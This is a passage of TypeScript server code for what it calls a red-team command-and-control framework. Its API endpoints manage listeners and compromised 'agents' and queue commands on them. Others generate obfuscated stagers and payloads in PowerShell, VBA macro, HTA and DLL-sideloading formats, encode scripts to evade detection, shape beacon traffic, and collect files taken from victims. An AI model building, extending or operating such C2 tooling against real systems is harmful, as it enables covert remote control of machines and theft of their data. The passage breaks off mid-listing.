    pendingTasks,
    completedTasks,
    failedTasks,
    totalDownloads: downloadManager.getDownloads().length,
    uptime: Date.now() - serverStartTime.getTime(),
    version: VERSION
  };

  return c.json(createResponse(true, stats));
});

// ============================================================================
// LISTENER ENDPOINTS
// ============================================================================

/**
 * List all listeners
 */
app.get('/api/listeners', (c) => {
  const listeners = listenerManager.getListeners();
  return c.json(createResponse(true, {
    count: listeners.length,
    listeners: listeners.map(l => ({
      id: l.id,
      name: l.name,
      type: l.type,
      description: l.description,
      running: l.running,
      port: l.config.port,
      bindAddress: l.config.bindAddress,
      agentCount: l.agents.length,
      createdAt: l.createdAt,
      uptime: l.startedAt ? Date.now() - l.startedAt.getTime() : 0,
      stats: l.stats
    }))
  }));
});

/**
 * Create a new listener
 */
app.post('/api/listeners/create', async (c) => {
  try {
    const body = await c.req.json();
    const { name, type, description, bindAddress, port, secure, beaconInterval, jitter } = body;

    if (!name || !type) {
      return c.json(createResponse(false, null, 'Missing required fields: name, type'));
    }

    if (!['http', 'https', 'tcp', 'dns'].includes(type)) {
      return c.json(createResponse(false, null, 'Invalid listener type. Must be: http, https, tcp, dns'));
    }

    const listener = listenerManager.createListener({
      name,
      type,
      description,
      bindAddress,
      port,
      secure,
      beaconInterval,
      jitter
    });

    return c.json(createResponse(true, {
      id: listener.id,
      name: listener.name,
      type: listener.type,
      message: `Listener "${name}" created successfully. Use /api/listeners/${listener.id}/start to start it.`
    }));
  } catch (error) {
    return c.json(createResponse(false, null, 'Failed to create listener'));
  }
});

/**
 * Get listener details
 */
app.get('/api/listeners/:id', (c) => {
  const { id } = c.req.param();
  const listener = listenerManager.getListener(id);

  if (!listener) {
    return c.json(createResponse(false, null, 'Listener not found'), 404);
  }

  return c.json(createResponse(true, listener));
});

/**
 * Start a listener
 */
app.post('/api/listeners/:id/start', (c) => {
  const { id } = c.req.param();
  const result = listenerManager.startListener(id);

  if (!result.success) {
    return c.json(createResponse(false, null, result.message), 400);
  }

  return c.json(createResponse(true, { message: result.message }));
});

/**
 * Stop a listener
 */
app.post('/api/listeners/:id/stop', (c) => {
  const { id } = c.req.param();
  const result = listenerManager.stopListener(id);

  if (!result.success) {
    return c.json(createResponse(false, null, result.message), 400);
  }

  return c.json(createResponse(true, { message: result.message }));
});

/**
 * Delete a listener
 */
app.delete('/api/listeners/:id', (c) => {
  const { id } = c.req.param();
  const result = listenerManager.deleteListener(id);

  if (!result) {
    return c.json(createResponse(false, null, 'Listener not found'), 404);
  }

  return c.json(createResponse(true, { message: 'Listener deleted successfully' }));
});

// ============================================================================
// AGENT MANAGEMENT ENDPOINTS
// ============================================================================

/**
 * List all agents
 */
app.get('/api/agents', (c) => {
  const query = c.req.query();
  const includeDead = query.include_dead === 'true';
  const agents = includeDead ? agentManager.getAllAgents() : agentManager.getActiveAgents();

  return c.json(createResponse(true, {
    count: agents.length,
    agents: agents.map(a => ({
      id: a.id,
      sessionId: a.sessionId,
      hostname: a.hostname,
      username: a.username,
      domain: a.domain,
      internalIp: a.internalIp,
      externalIp: a.externalIp,
      os: a.os,
      osVersion: a.osVersion,
      osArch: a.osArch,
      processName: a.processName,
      processId: a.processId,
      integrityLevel: a.integrityLevel,
      isAdmin: a.isAdmin,
      isElevated: a.isElevated,
      firstSeen: a.firstSeen,
      lastCheckin: a.lastCheckin,
      lastCheckinAgo: timeAgo(a.lastCheckin),
      sleepInterval: a.sleepInterval,
      jitter: a.jitter,
      killed: a.killed,
      listenerId: a.listenerId,
      taskCount: a.tasks.length,
      resultCount: a.results.length
    }))
  }));
});

/**
 * Get agent details
 */
app.get('/api/agents/:id', (c) => {
  const { id } = c.req.param();
  const agent = agentManager.getAgent(id);

  if (!agent) {
    return c.json(createResponse(false, null, 'Agent not found'), 404);
  }

  return c.json(createResponse(true, {
    ...agent,
    lastCheckinAgo: timeAgo(agent.lastCheckin),
    firstSeenAgo: timeAgo(agent.firstSeen),
    uptime: Date.now() - agent.firstSeen.getTime()
  }));
});

/**
 * Send task to agent
 */
app.post('/api/agents/:id/task', async (c) => {
  try {
    const { id } = c.req.param();
    const body = await c.req.json();
    const { command, module: moduleName, params, priority, timeout } = body;

    const agent = agentManager.getAgent(id);
    if (!agent) {
      return c.json(createResponse(false, null, 'Agent not found'), 404);
    }

    if (agent.killed) {
      return c.json(createResponse(false, null, 'Agent is killed'), 400);
    }

    if (!command && !moduleName) {
      return c.json(createResponse(false, null, 'Must specify command or module'));
    }

    const task: Task = {
      id: generateId('task'),
      agentId: id,
      command: command || moduleName,
      moduleName: moduleName || 'custom',
      params: params || {},
      createdAt: new Date(),
      status: 'pending',
      priority: priority || 'normal',
      timeout: timeout || 300000
    };

    agentManager.addTask(id, task);

    return c.json(createResponse(true, {
      task_id: task.id,
      command: task.command,
      status: 'queued',
      message: `Task queued for agent ${agent.hostname}`
    }));
  } catch (error) {
    return c.json(createResponse(false, null, 'Invalid request body'));
  }
});

/**
 * Kill/terminate agent
 */
app.delete('/api/agents/:id/kill', (c) => {
  const { id } = c.req.param();
  const result = agentManager.killAgent(id);

  if (!result) {
    return c.json(createResponse(false, null, 'Agent not found or already killed'), 404);
  }

  return c.json(createResponse(true, { message: 'Kill command sent to agent' }));
});

/**
 * Get agent task history
 */
app.get('/api/agents/:id/tasks', (c) => {
  const { id } = c.req.param();
  const query = c.req.query();
  const limit = parseInt(query.limit || '50', 10);

  const tasks = agentManager.getTaskHistory(id, limit);

  return c.json(createResponse(true, {
    count: tasks.length,
    tasks: tasks.map(t => ({
      id: t.id,
      command: t.command,
      module: t.moduleName,
      params: t.params,
      status: t.status,
      priority: t.priority,
      createdAt: t.createdAt,
      sentAt: t.sentAt,
      hasResult: !!t.result
    }))
  }));
});

/**
 * Get agent results
 */
app.get('/api/agents/:id/results', (c) => {
  const { id } = c.req.param();
  const query = c.req.query();
  const limit = parseInt(query.limit || '50', 10);

  const results = agentManager.getResults(id, limit);

  return c.json(createResponse(true, {
    count: results.length,
    results: results.map(r => ({
      taskId: r.taskId,
      output: r.output.substring(0, 1000) + (r.output.length > 1000 ? '...' : ''),
      error: r.error,
      exitCode: r.exitCode,
      completedAt: r.completedAt,
      isDownload: r.isDownload,
      downloadName: r.downloadName,
      executionTime: r.executionTime
    }))
  }));
});

// ============================================================================
// PAYLOAD GENERATION ENDPOINTS
// ============================================================================

/**
 * List available payload formats
 */
app.get('/api/payload/formats', (c) => {
  const formats = [
    { format: 'powershell', platform: 'windows', description: 'PowerShell script payload' },
    { format: 'csharp', platform: 'windows', description: 'C# source code payload' },
    { format: 'vba', platform: 'windows', description: 'VBA macro for Office documents' },
    { format: 'hta', platform: 'windows', description: 'HTML Application payload' },
    { format: 'bash', platform: 'linux', description: 'Bash shell script payload' },
    { format: 'python', platform: 'cross-platform', description: 'Python script payload' },
    { format: 'elf', platform: 'linux', description: 'ELF binary payload' },
    { format: 'macho', platform: 'macos', description: 'Mach-O binary payload' },
    { format: 'javascript', platform: 'web', description: 'JavaScript/web payload' }
  ];

  return c.json(createResponse(true, formats));
});

/**
 * Generate payload
 */
app.post('/api/payload/generate', async (c) => {
  try {
    const body = await c.req.json();
    const {
      format,
      listener_url,
      obfuscation_level = 1,
      sleep_interval = 5000,
      jitter = 20,
      kill_date,
      working_hours,
      proxy_config,
      evasion_techniques = []
    } = body;

    if (!format || !listener_url) {
      return c.json(createResponse(false, null, 'Missing required fields: format, listener_url'));
    }

    const options: PayloadOptions = {
      format,
      listenerUrl: listener_url,
      obfuscationLevel: obfuscation_level,
      sleepInterval: sleep_interval,
      jitter,
      killDate: kill_date,
      workingHours: working_hours,
      proxyConfig: proxy_config,
      evasionTechniques: evasion_techniques
    };

    let payload: string;

    switch (format) {
      case 'powershell':
        payload = payloadGenerator.generatePowerShell(listener_url, options);
        break;
      case 'csharp':
        payload = payloadGenerator.generateCSharp(listener_url, options);
        break;
      case 'bash':
        payload = payloadGenerator.generateBash(listener_url, options);
        break;
      case 'python':
        payload = payloadGenerator.generatePython(listener_url, options);
        break;
      case 'vba':
        payload = payloadGenerator.generateMacro(listener_url, options);
        break;
      case 'hta':
        payload = payloadGenerator.generateHTA(listener_url, options);
        break;
      case 'javascript':
        payload = payloadGenerator.generateJavaScript(listener_url, options);
        break;
      default:
        return c.json(createResponse(false, null, `Unsupported format: ${format}`));
    }

    return c.json(createResponse(true, {
      format,
      payload,
      size: payload.length,
      options_used: options,
      generated_at: new Date().toISOString()
    }));
  } catch (error) {
    return c.json(createResponse(false, null, 'Failed to generate payload'));
  }
});

// ============================================================================
// MODULE ENDPOINTS
// ============================================================================

/**
 * List all available modules
 */
app.get('/api/modules', (c) => {
  const query = c.req.query();
  const category = query.category as ModuleCategory | undefined;
  const search = query.search;

  let modules;

  if (search) {
    modules = moduleExecutor.searchModules(search);
  } else if (category) {
    modules = moduleExecutor.getModulesByCategory(category);
  } else {
    modules = moduleExecutor.getAvailableModules();
  }

  return c.json(createResponse(true, {
    count: modules.length,
    categories: [...new Set(modules.map(m => m.category))],
    modules: modules.map(m => ({
      name: m.name,
      category: m.category,
      description: m.description,
      version: m.version,
      author: m.author,
      mitreIds: m.mitreIds,
      platforms: m.platforms,
      dangerous: m.dangerous,
      needsAdmin: m.needsAdmin,
      params: m.params,
      examples: m.examples
    }))
  }));
});

/**
 * Get module details
 */
app.get('/api/modules/:name', (c) => {
  const { name } = c.req.param();
  const module = moduleExecutor.getModule(name);

  if (!module) {
    return c.json(createResponse(false, null, 'Module not found'), 404);
  }

  return c.json(createResponse(true, module));
});

/**
 * Execute module on agent
 */
app.post('/api/modules/:name/execute', async (c) => {
  try {
    const { name } = c.req.param();
    const body = await c.req.json();
    const { agent_id, params = {} } = body;

    if (!agent_id) {
      return c.json(createResponse(false, null, 'Missing agent_id'));
    }

    const agent = agentManager.getAgent(agent_id);
    if (!agent) {
      return c.json(createResponse(false, null, 'Agent not found'), 404);
    }

    // Create task for the module execution
    const task: Task = {
      id: generateId('task'),
      agentId: agent_id,
      command: name,
      moduleName: name,
      params,
      createdAt: new Date(),
      status: 'pending',
      priority: 'normal',
      timeout: 300000
    };

    agentManager.addTask(agent_id, task);

    // For demo mode, simulate immediate execution
    if (DEMO_MODE.enabled) {
      const result = await moduleExecutor.executeModule(agent_id, name, params);
      agentManager.addResult(result);

      return c.json(createResponse(true, {
        task_id: task.id,
        module: name,
        status: 'completed',
        result: {
          output: result.output,
          error: result.error,
          exitCode: result.exitCode,
          isDownload: result.isDownload,
          downloadName: result.downloadName,
          executionTime: result.executionTime
        }
      }));
    }

    return c.json(createResponse(true, {
      task_id: task.id,
      module: name,
      status: 'queued',
      message: `Module "${name}" queued for execution on ${agent.hostname}`
    }));
  } catch (error) {
    return c.json(createResponse(false, null, 'Failed to execute module'));
  }
});

// ============================================================================
// DOWNLOAD ENDPOINTS
// ============================================================================

/**
 * List all downloads
 */
app.get('/api/downloads', (c) => {
  const query = c.req.query();
  const agentId = query.agent_id;

  const downloads = agentId 
    ? downloadManager.getAgentDownloads(agentId)
    : downloadManager.getDownloads();

  return c.json(createResponse(true, {
    count: downloads.length,
    total_size: downloadManager.getTotalSize(),
    downloads: downloads.map(d => ({
      id: d.id,
      agentId: d.agentId,
      filename: d.filename,
      size: d.size,
      sizeFormatted: formatBytes(d.size),
      downloadedAt: d.downloadedAt,
      checksum: d.checksum
    }))
  }));
});

/**
 * Get download details
 */
app.get('/api/downloads/:id', (c) => {
  const { id } = c.req.param();
  const download = downloadManager.getDownload(id);

  if (!download) {
    return c.json(createResponse(false, null, 'Download not found'), 404);
  }

  return c.json(createResponse(true, download));
});

// ============================================================================
// STAGER MANAGEMENT ENDPOINTS
// ============================================================================

/**
 * List all generated stagers
 */
app.get('/api/stagers', (c) => {
  const query = c.req.query();
  const format = query.format;
  
  const stagers = format 
    ? stagerManager.getStagersByFormat(format)
    : stagerManager.getStagers();

  return c.json(createResponse(true, {
    count: stagers.length,
    totalGenerated: stagerManager.getCount(),
    stagers: stagers.map(s => ({
      id: s.id,
      name: s.name,
      format: s.format,
      listenerId: s.listenerId,
      createdAt: s.createdAt,
      downloads: s.downloads,
      lastDownloaded: s.lastDownloaded,
      payloadSize: Buffer.from(s.payload, 'base64').length,
      options: {
        obfuscationLevel: s.options.obfuscationLevel,
        timeout: s.options.timeout,
        jitter: s.options.jitter,
        encoding: s.options.encoding || 'none'
      }
    }))
  }));
});

/**
 * Get stager details and payload
 */
app.get('/api/stagers/:id', (c) => {
  const { id } = c.req.param();
  const query = c.req.query();
  const includePayload = query.payload === 'true';
  
  const stager = stagerManager.getStager(id);
  if (!stager) {
    return c.json(createResponse(false, null, 'Stager not found'), 404);
  }

  // Record download if payload is requested
  if (includePayload) {
    stagerManager.recordDownload(id);
  }

  return c.json(createResponse(true, {
    ...stager,
    payload: includePayload ? stager.payload : undefined,
    payloadPreview: !includePayload ? stager.payload.substring(0, 100) + '...' : undefined
  }));
});

/**
 * Generate a new stager/payload
 */
app.post('/api/stagers/generate', async (c) => {
  try {
    const body = await c.req.json();
    const {
      format,
      listener_url,
      encoding = 'none',
      obfuscation_level = 1,
      timeout = 5000,
      jitter = 20,
      proxy_config,
      additional_options
    } = body;

    if (!format || !listener_url) {
      return c.json(createResponse(false, null, 'Missing required fields: format, listener_url'));
    }

    const validFormats = ['powershell', 'bash', 'python', 'exe', 'dll', 'hta', 'macro'];
    if (!validFormats.includes(format)) {
      return c.json(createResponse(false, null, `Invalid format. Must be one of: ${validFormats.join(', ')}`));
    }

    const options: StagerOptions = {
      format,
      listenerUrl: listener_url,
      encoding: encoding as StagerOptions['encoding'],
      obfuscationLevel: obfuscation_level,
      timeout,
      jitter,
      proxyConfig: proxy_config,
      additionalOptions: additional_options
    };

    const stager = stagerManager.generateStager(options);

    activityLogger.log('success', 'stager', `Generated ${format} stager`, { stagerId: stager.id });

    return c.json(createResponse(true, {
      id: stager.id,
      name: stager.name,
      format: stager.format,
      listenerUrl: stager.listenerId,
      createdAt: stager.createdAt,
      payloadSize: Buffer.from(stager.payload, 'base64').length,
      downloadUrl: `/api/stagers/${stager.id}?payload=true`,
      message: `Stager generated successfully. Use GET /api/stagers/${stager.id}?payload=true to retrieve.`
    }));
  } catch (error) {
    activityLogger.log('error', 'stager', `Failed to generate stager: ${error}`);
    return c.json(createResponse(false, null, 'Failed to generate stager'));
  }
});

/**
 * Delete a stager
 */
app.delete('/api/stagers/:id', (c) => {
  const { id } = c.req.param();
  
  const result = stagerManager.deleteStager(id);
  if (!result) {
    return c.json(createResponse(false, null, 'Stager not found'), 404);
  }

  activityLogger.log('info', 'stager', `Deleted stager ${id}`);
  return c.json(createResponse(true, { message: 'Stager deleted successfully' }));
});

/**
 * Get available stager formats
 */
app.get('/api/stagers/formats', (c) => {
  const formats = [
    { format: 'powershell', platform: 'Windows', description: 'PowerShell script with beacon functionality', extension: '.ps1' },
    { format: 'bash', platform: 'Linux/macOS', description: 'Bash shell script agent', extension: '.sh' },
    { format: 'python', platform: 'Cross-platform', description: 'Python script agent', extension: '.py' },
    { format: 'exe', platform: 'Windows', description: 'C/C++ executable template (source code)', extension: '.c' },
    { format: 'dll', platform: 'Windows', description: 'DLL template for sideloading/injection', extension: '.c' },
    { format: 'hta', platform: 'Windows', description: 'HTML Application payload', extension: '.hta' },
    { format: 'macro', platform: 'Windows', description: 'VBA macro for Office documents', extension: '.vba' }
  ];

  return c.json(createResponse(true, formats));
});

// ============================================================================
// OBFUSCATION ENDPOINTS
// ============================================================================

/**
 * Obfuscate PowerShell script
 */
app.post('/api/obfuscate/powershell', async (c) => {
  try {
    const body = await c.req.json();
    const { script, level = 1 } = body;

    if (!script) {
      return c.json(createResponse(false, null, 'Missing script parameter'));
    }

    if (level < 1 || level > 4) {
      return c.json(createResponse(false, null, 'Level must be between 1 and 4'));
    }

    const result = obfuscationEngine.obfuscatePowerShell(script, level);

    activityLogger.log('info', 'obfuscation', `Obfuscated PowerShell script (level ${level})`);

    return c.json(createResponse(true, result));
  } catch (error) {
    return c.json(createResponse(false, null, 'Obfuscation failed'));
  }
});

/**
 * Encode/obfuscate CMD command
 */
app.post('/api/obfuscate/cmd', async (c) => {
  try {
    const body = await c.req.json();
    const { command } = body;

    if (!command) {
      return c.json(createResponse(false, null, 'Missing command parameter'));
    }

    const result = obfuscationEngine.obfuscateCMD(command);

    activityLogger.log('info', 'obfuscation', 'Obfuscated CMD command');

    return c.json(createResponse(true, result));
  } catch (error) {
    return c.json(createResponse(false, null, 'Obfuscation failed'));
  }
});

/**
 * Base64 variations encoding
 */
app.post('/api/obfuscate/base64', async (c) => {
  try {
    const body = await c.req.json();
    const { input, variation = 0 } = body;

    if (!input) {
      return c.json(createResponse(false, null, 'Missing input parameter'));
    }

    const result = obfuscationEngine.obfuscateBase64(input, variation);

    activityLogger.log('info', 'obfuscation', `Applied base64 variation ${variation}`);

    return c.json(createResponse(true, result));
  } catch (error) {
    return c.json(createResponse(false, null, 'Encoding failed'));
  }
});

/**
 * XOR encoding with key
 */
app.post('/api/obfuscate/xor', async (c) => {
  try {
    const body = await c.req.json();
    const { input, key } = body;

    if (!input) {
      return c.json(createResponse(false, null, 'Missing input parameter'));
    }

    const result = obfuscationEngine.obfuscateXOR(input, key);

    activityLogger.log('info', 'obfuscation', 'Applied XOR encoding');

    return c.json(createResponse(true, result));
  } catch (error) {
    return c.json(createResponse(false, null, 'XOR encoding failed'));
  }
});

/**
 * Custom encoding chain
 */
app.post('/api/obfuscate/custom', async (c) => {
  try {
    const body = await c.req.json();
    const { input, chain } = body;

    if (!input) {
      return c.json(createResponse(false, null, 'Missing input parameter'));
    }

    if (!chain || !Array.isArray(chain)) {
      return c.json(createResponse(false, null, 'Missing or invalid chain parameter (must be array)'));
    }

    const validSteps = ['base64', 'reverse', 'xor', 'url_encode', 'hex', 'rot13', 'double_base64'];
    const invalidSteps = chain.filter(step => !validSteps.includes(step.toLowerCase()));
    if (invalidSteps.length > 0) {
      return c.json(createResponse(false, null, `Invalid chain steps: ${invalidSteps.join(', ')}. Valid steps: ${validSteps.join(', ')}`));
    }

    const result = obfuscationEngine.obfuscateCustom(input, chain);

    activityLogger.log('info', 'obfuscation', `Applied custom chain: ${chain.join(' -> ')}`);

    return c.json(createResponse(true, result));
  } catch (error) {
    return c.json(createResponse(false, null, 'Custom encoding failed'));
  }
});

/**
 * List available obfuscation techniques
 */
app.get('/api/obfuscate/techniques', (c) => {
  const techniques = obfuscationEngine.getAvailableTechniques();
  return c.json(createResponse(true, techniques));
});

// ============================================================================
// TRAFFIC PROFILE ENDPOINTS
// ============================================================================

/**
 * List all available traffic profiles
 */
app.get('/api/profiles', (c) => {
  const profiles = trafficProfileManager.getAllProfiles();
  
  return c.json(createResponse(true, {
    count: profiles.length,
    profiles: profiles.map(p => ({
      name: p.name,
      description: p.description,
      userAgent: p.userAgent,
      headers: p.headers,
      sleepJitter: p.sleepJitter,
      getUri: p.getUri,
      postUri: p.postUri,
      requestFormat: p.requestFormat,
      encoding: p.encoding
    }))
  }));
});

/**
 * Get specific traffic profile
 */
app.get('/api/profiles/:name', (c) => {
  const { name } = c.req.param();
  const profile = trafficProfileManager.getProfile(name);
  
  if (!profile) {
    return c.json(createResponse(false, null, 'Profile not found'), 404);
  }
  
  // Generate random headers to show what they'd look like
  const sampleHeaders = trafficProfileManager.generateRandomHeaders(profile);
  
  return c.json(createResponse(true, {
    ...profile,
    sampleHeaders
  }));
});

/**
 * Set active profile for a listener
 */
app.post('/api/listeners/:id/profile', async (c) => {
  try {
    const { id } = c.req.param();
    const body = await c.req.json();
    const { profile_name } = body;
    
    if (!profile_name) {
      return c.json(createResponse(false, null, 'Missing profile_name parameter'));
    }
    
    const success = trafficProfileManager.setActiveProfile(id, profile_name);
    if (!success) {
      return c.json(createResponse(false, null, 'Invalid profile name or listener not found'));
    }
    
    activityLogger.log('success', 'listener', `Set profile '${profile_name}' on listener ${id}`);
    
    return c.json(createResponse(true, {
      message: `Profile '${profile_name}' set for listener`,
      profile: trafficProfileManager.getActiveProfile(id)
    }));
  } catch (error) {
    return c.json(createResponse(false, null, 'Failed to set profile'));
  }
});

// ============================================================================
// DASHBOARD SUB-ENDPOINTS
// ============================================================================

/**
 * Dashboard statistics endpoint
 */
app.get('/api/dashboard/stats', (c) => {
  const agentCounts = agentManager.getAgentCount();
  const listeners = listenerManager.getListeners();
  const activeListeners = listeners.filter(l => l.running);
  const modules = moduleExecutor.getAvailableModules();
  
  // Calculate task statistics
  let totalTasks = 0;
  let pendingTasks = 0;
  let completedTasks = 0;
  let failedTasks = 0;
  
  for (const agent of agentManager.getAllAgents()) {
    for (const task of agent.tasks) {
      totalTasks++;
      switch (task.status) {
        case 'pending': pendingTasks++; break;
        case 'completed': completedTasks++; break;
        case 'error': failedTasks++; break;
      }
    }
  }
  
  // Module statistics by category
  const moduleCategories: Record<string, number> = {};
  modules.forEach(m => {
    moduleCategories[m.category] = (moduleCategories[m.category] || 0) + 1;
  });
  
  // Agent OS distribution
  const osDistribution: Record<string, number> = {};
  agentManager.getAllAgents().forEach(a => {
    osDistribution[a.os] = (osDistribution[a.os] || 0) + 1;
  });
  
  // Listener type distribution
  const listenerTypeDistribution: Record<string, number> = {};
  listeners.forEach(l => {
    listenerTypeDistribution[l.type] = (listenerTypeDistribution[l.type] || 0) + 1;
  });

  const stats = {
    overview: {
      totalListeners: listeners.length,
      activeListeners: activeListeners.length,
      totalAgents: agentCounts.total,
      activeAgents: agentCounts.active,
      deadAgents: agentCounts.dead,
      totalTasks,
      pendingTasks,
      completedTasks,
      failedTasks,
      totalDownloads: downloadManager.getDownloads().length,
      totalStagers: stagerManager.getCount(),
      totalModules: modules.length,
      uptime: Date.now() - serverStartTime.getTime(),
      version: VERSION
    },
    agents: {
      osDistribution,
      integrityDistribution: {
        high: agentManager.getAllAgents().filter(a => a.integrityLevel === 'high').length,
        medium: agentManager.getAllAgents().filter(a => a.integrityLevel === 'medium').length,
        system: agentManager.getAllAgents().filter(a => a.integrityLevel === 'system').length,
        low: agentManager.getAllAgents().filter(a => a.integrityLevel === 'low').length
      },
      adminCount: agentManager.getAllAgents().filter(a => a.isAdmin).length
    },
    listeners: {
      typeDistribution: listenerTypeDistribution,
      totalConnections: listeners.reduce((sum, l) => sum + l.stats.totalConnections, 0),
      bytesReceived: listeners.reduce((sum, l) => sum + l.stats.bytesReceived, 0),
      bytesSent: listeners.reduce((sum, l) => sum + l.stats.bytesSent, 0)
    },
    modules: {
      categories: moduleCategories,
      dangerousCount: modules.filter(m => m.dangerous).length,
      needsAdminCount: modules.filter(m => m.needsAdmin).length
    },
    timestamp: new Date().toISOString()
  };
  
  return c.json(createResponse(true, stats));
});

/**
 * Recent activity feed endpoint
 */
app.get('/api/dashboard/activity', (c) => {
  const query = c.req.query();
  const limit = parseInt(query.limit || '50', 10);
  const type = query.type as ActivityLogEntry['type'] | undefined;
  
  let activities;
  if (type) {
    activities = activityLogger.getByType(type).slice(0, limit);
  } else {
    activities = activityLogger.getRecent(limit);
  }
  
  return c.json(createResponse(true, {
    count: activities.length,
    totalLogged: activityLogger.getCount(),
    activities: activities.map(a => ({
      id: a.id,
      timestamp: a.timestamp,
      type: a.type,
      category: a.category,
      message: a.message,
      details: a.details,
      timeAgo: timeAgo(a.timestamp)
    }))
  }));
});

/**
 * Data for visualization/graphs endpoint
 */
app.get('/api/dashboard/graph', (c) => {
  const query = c.req.query();
  const hours = parseInt(query.hours || '24', 10);
  const graphType = query.type || 'activity';
  
  switch (graphType) {
    case 'activity': {
      const distribution = activityLogger.getHourlyDistribution(hours);
      const counts = activityLogger.getActivityCounts(hours);
      
      return c.json(createResponse(true, {
        type: 'activity_over_time',
        period: `${hours}h`,
        data: distribution,
        summary: counts,
        labels: distribution.map(d => d.hour)
      }));
    }
    
    case 'agents': {
      const agents = agentManager.getAllAgents();
      // Agent check-in timeline (simulated)
      const now = Date.now();
      const timeline = Array.from({ length: hours }, (_, i) => {
        const hourStart = now - (hours - i) * 60 * 60 * 1000;
        return {
          timestamp: new Date(hourStart).toISOString(),
          checkins: Math.floor(Math.random() * agents.length * 2), // Simulated
          newAgents: i === hours - 1 ? 1 : 0
        };
      });
      
      return c.json(createResponse(true, {
        type: 'agent_activity',
        period: `${hours}h`,
        data: timeline,
        totalAgents: agents.length,
        activeAgents: agentManager.getAgentCount().active
      }));
    }
    
    case 'modules': {
      const modules = moduleExecutor.getAvailableModules();
      const categoryData = Object.entries(
        modules.reduce((acc, m) => {
          acc[m.category] = (acc[m.category] || 0) + 1;
          return acc;
        }, {} as Record<string, number>)
      ).map(([category, count]) => ({ category, count }));
      
      return c.json(createResponse(true, {
        type: 'module_distribution',
        data: categoryData,
        totalModules: modules.length
      }));
    }
    
    case 'listeners': {
      const listeners = listenerManager.getListeners();
      const listenerData = listeners.map(l => ({
        name: l.name,
        type: l.type,
        running: l.running,
        connections: l.stats.totalConnections,
        agents: l.agents.length,
        uptime: l.startedAt ? Date.now() - l.startedAt.getTime() : 0
      }));
      
      return c.json(createResponse(true, {
        type: 'listener_status',
        data: listenerData,
        totalListeners: listeners.length,
        activeListeners: listeners.filter(l => l.running).length
      }));
    }
    
    default:
      // Return all graphs combined
      const distribution = activityLogger.getHourlyDistribution(hours);
      const agents = agentManager.getAllAgents();
      const modules = moduleExecutor.getAvailableModules();
      const listeners = listenerManager.getListeners();
      
      return c.json(createResponse(true, {
        activity: {
          data: distribution,
          summary: activityLogger.getActivityCounts(hours)
        },
        agents: {
          total: agents.length,
          active: agentManager.getAgentCount().active,
          osBreakdown: [...new Set(agents.map(a => a.os))]
        },
        modules: {
          total: modules.length,
          categories: [...new Set(modules.map(m => m.category))].length
        },
        listeners: {
          total: listeners.length,
          active: listeners.filter(l => l.running).length
        },
        period: `${hours}h`
      }));
  }
});

// ============================================================================
// AGENT REMOVE ENDPOINT
// ============================================================================

/**
 * Remove an agent completely from the database
 */
app.delete('/api/agents/:id/remove', (c) => {
  const { id } = c.req.param();
  
  const agent = agentManager.getAgent(id);
  if (!agent) {
    return c.json(createResponse(false, null, 'Agent not found'), 404);
  }
  
  const hostname = agent.hostname;
  const result = agentManager.removeAgent(id);
  
  if (result) {
    activityLogger.log('info', 'agent', `Removed agent ${hostname} (${id})`);
    return c.json(createResponse(true, { 
      message: `Agent '${hostname}' removed successfully`,
      removedAgentId: id 
    }));
  }
  
  return c.json(createResponse(false, null, 'Failed to remove agent'));
});

// ============================================================================
// ENCRYPTION UTILITIES ENDPOINT
// ============================================================================

/**
 * Encrypt data (utility endpoint)
 */
app.post('/api/utils/encrypt', async (c) => {
  try {
    const body = await c.req.json();
    const { plaintext, key } = body;

    if (!plaintext) {
      return c.json(createResponse(false, null, 'Missing plaintext'));
    }

    const encrypted = encrypt(plaintext, key ? getEncryptionKey(key) : undefined);

    return c.json(createResponse(true, {
      encrypted: encrypted.encrypted,
      iv: encrypted.iv,
      tag: encrypted.tag,
      algorithm: ENCRYPTION_CONFIG.algorithm
    }));
  } catch (error) {
    return c.json(createResponse(false, null, 'Encryption failed'));
  }
});

/**
 * Decrypt data (utility endpoint)
 */
app.post('/api/utils/decrypt', async (c) => {
  try {
    const body = await c.req.json();
    const { encrypted, iv, tag, key } = body;

    if (!encrypted || !iv || !tag) {
      return c.json(createResponse(false, null, 'Missing required fields: encrypted, iv, tag'));
    }

    const decrypted = decrypt(encrypted, iv, tag, key ? getEncryptionKey(key) : undefined);

    return c.json(createResponse(true, {
      plaintext: decrypted,
      algorithm: ENCRYPTION_CONFIG.algorithm
    }));
  } catch (error) {
    return c.json(createResponse(false, null, 'Decryption failed. Invalid data or key.'));
  }
});

/**
 * Hash data (utility endpoint)
 */
app.post('/api/utils/hash', async (c) => {
  try {
    const body = await c.req.json();
    const { data, algorithm = 'sha256' } = body;

    if (!data) {
      return c.json(createResponse(false, null, 'Missing data'));
    }

    const hash = createHash(algorithm).update(data).digest('hex');

    return c.json(createResponse(true, {
      hash,
      algorithm,
      input_length: data.length
    }));
  } catch (error) {
    return c.json(createResponse(false, null, 'Hash computation failed'));
  }
});

// ============================================================================
// HELPERS
// ============================================================================

/**
 * Format bytes to human-readable string
 */
function formatBytes(bytes: number): string {
  if (bytes === 0) return '0 Bytes';
  const k = 1024;
  const sizes = ['Bytes', 'KB', 'MB', 'GB', 'TB'];
  const i = Math.floor(Math.log(bytes) / Math.log(k));
  return parseFloat((bytes / Math.pow(k, i)).toFixed(2)) + ' ' + sizes[i];
}

// ============================================================================
// ROOT ENDPOINT
// ============================================================================

/**
 * Root endpoint - API overview
 */
app.get('/', (c) => {
  return c.json({
    name: FRAMEWORK_NAME,
    version: VERSION,
    description: 'Red Team Command & Control Framework',
    documentation: '/api/docs',
    endpoints: {
      health: 'GET /api/health',
      dashboard: 'GET /api/dashboard',
      dashboardStats: 'GET /api/dashboard/stats',
      dashboardActivity: 'GET /api/dashboard/activity',
      dashboardGraph: 'GET /api/dashboard/graph',
      
      // Agent endpoints
      agentCheckin: 'POST /api/agent/checkin',
      agentTaskResult: 'POST /api/agent/task/result',
      agentDownload: 'POST /api/agent/download',
      
      // Listener management
      listListeners: 'GET /api/listeners',
      createListener: 'POST /api/listeners/create',
      listenerDetails: 'GET /api/listeners/:id',
      startListener: 'POST /api/listeners/:id/start',
      stopListener: 'POST /api/listeners/:id/stop',
      deleteListener: 'DELETE /api/listeners/:id',
      setListenerProfile: 'POST /api/listeners/:id/profile',
      
      // Agent management
      listAgents: 'GET /api/agents',
      agentDetails: 'GET /api/agents/:id',
      sendTask: 'POST /api/agents/:id/task',
      killAgent: 'DELETE /api/agents/:id/kill',
      removeAgent: 'DELETE /api/agents/:id/remove',
      agentTasks: 'GET /api/agents/:id/tasks',
      agentResults: 'GET /api/agents/:id/results',
      
      // Stager management
